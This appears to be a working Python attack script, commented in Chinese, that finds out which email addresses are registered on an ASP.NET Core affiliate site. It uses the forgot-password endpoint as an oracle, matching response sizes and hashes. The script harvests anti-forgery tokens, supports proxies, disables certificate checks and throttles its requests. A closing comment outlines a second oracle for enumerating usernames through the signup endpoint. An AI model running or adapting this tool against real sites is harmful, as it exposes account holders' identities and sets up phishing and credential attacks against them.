# -*- coding: utf-8 -*-
"""affiliate /Password/Forgot 邮箱存在性枚举（两档 oracle）
适用：ASP.NET Core 联盟站，忘记密码表单为 multipart + __RequestVerificationToken
判据：200/203B/909191871a57=存在(未激活/未审批)  200/168B/82b95b949880=不存在  400/0B=token 问题
"""
import argparse, hashlib, re, sys, time

import requests
import urllib3

urllib3.disable_warnings()
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

HIT_LEN = 203      # 已注册（未激活/未审批）
HIT_MD5 = "909191871a57"
MISS_LEN = 168     # 从未出现
MISS_MD5 = "82b95b949880"


def new_session(proxy):
    s = requests.Session()
    s.trust_env = False          # 关键：忽略环境变量里的代理，否则容易被改写响应
    if proxy:
        s.proxies = {"http": proxy, "https": proxy}
    s.verify = False
    return s


def get_token(s, host):
    r = s.get(host.rstrip("/") + "/en/Password",
              headers={"User-Agent": UA, "Accept": "text/html,*/*;q=0.8"},
              timeout=60, allow_redirects=True)
    m = re.search(r'name="__RequestVerificationToken"[^>]*value="([^"]+)"', r.text)
    if not m:
        m = re.search(r'value="([^"]+)"[^>]*name="__RequestVerificationToken"', r.text)
    return m.group(1) if m else None


def probe(s, host, token, email):
    url = host.rstrip("/") + "/Password/Forgot"
    files = [("__RequestVerificationToken", (None, token)), ("Email", (None, email))]
    r = s.post(url, files=files, timeout=60, allow_redirects=False,
               headers={"User-Agent": UA,
                        "X-Requested-With": "XMLHttpRequest",
                        "Referer": host.rstrip("/") + "/en/Password",
                        "Origin": host.rstrip("/"),
                        "Accept": "application/json, text/javascript, */*; q=0.01"})
    md5 = hashlib.md5(r.content).hexdigest()[:12]
    n = len(r.content)
    if r.status_code == 400 and n == 0:
        verdict = "TOKEN_INVALID"
    elif r.status_code == 200 and n == HIT_LEN and md5 == HIT_MD5:
        verdict = "EXISTS"
    elif r.status_code == 200 and n == MISS_LEN and md5 == MISS_MD5:
        verdict = "NOT_EXISTS"
    else:
        verdict = "UNKNOWN"
    return verdict, r.status_code, n, md5, r.text[:200]


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", required=True, help="https://<affiliate-host>")
    ap.add_argument("--emails", required=True, help="待探测邮箱列表，一行一个")
    ap.add_argument("--proxy", default="", help="如 socks5h://127.0.0.1:19072，留空=直连")
    ap.add_argument("--delay", type=float, default=3.0, help="每发间隔秒（串行，别并发）")
    a = ap.parse_args()

    s = new_session(a.proxy)
    token = get_token(s, a.host)
    if not token:
        sys.exit("[-] 取不到 __RequestVerificationToken，检查路径/出口")
    print(f"[*] token len={len(token)}", flush=True)

    emails = [x.strip() for x in open(a.emails) if x.strip() and not x.startswith("#")]
    for i, em in enumerate(emails):
        if i:
            time.sleep(a.delay)
        try:
            v, code, n, md5, body = probe(s, a.host, token, em)
        except Exception as e:
            print(f"{em}\tERROR\t{e!r}", flush=True)
            continue
        print(f"{em}\t{v}\t{code}/{n}B/{md5}\t{body[:90]}", flush=True)
        if v == "TOKEN_INVALID":          # token 掉了就重取一次
            token = get_token(s, a.host) or token


# 补充：同源会员名维三档（需完整注册体 + 图形验证码，成本高于邮箱维，仅按需使用）
#   POST /Signup/Index  (multipart)
#     37B  {"IsOk":true,"Code":0}                       -> 会员名可用未绑定
#     95B  {"IsOk":false,"Code":102,"Message":"Player Username has been used…"} -> 已被绑定
#     103B {"IsOk":false,"Code":0,"Message":"The payment account you entered does not exist…"} -> 会员名不存在
#   注意：该通道每次需要新的 Captcha，且一次提交只回答一个名字，速率远低于邮箱维。

if __name__ == "__main__":
    main()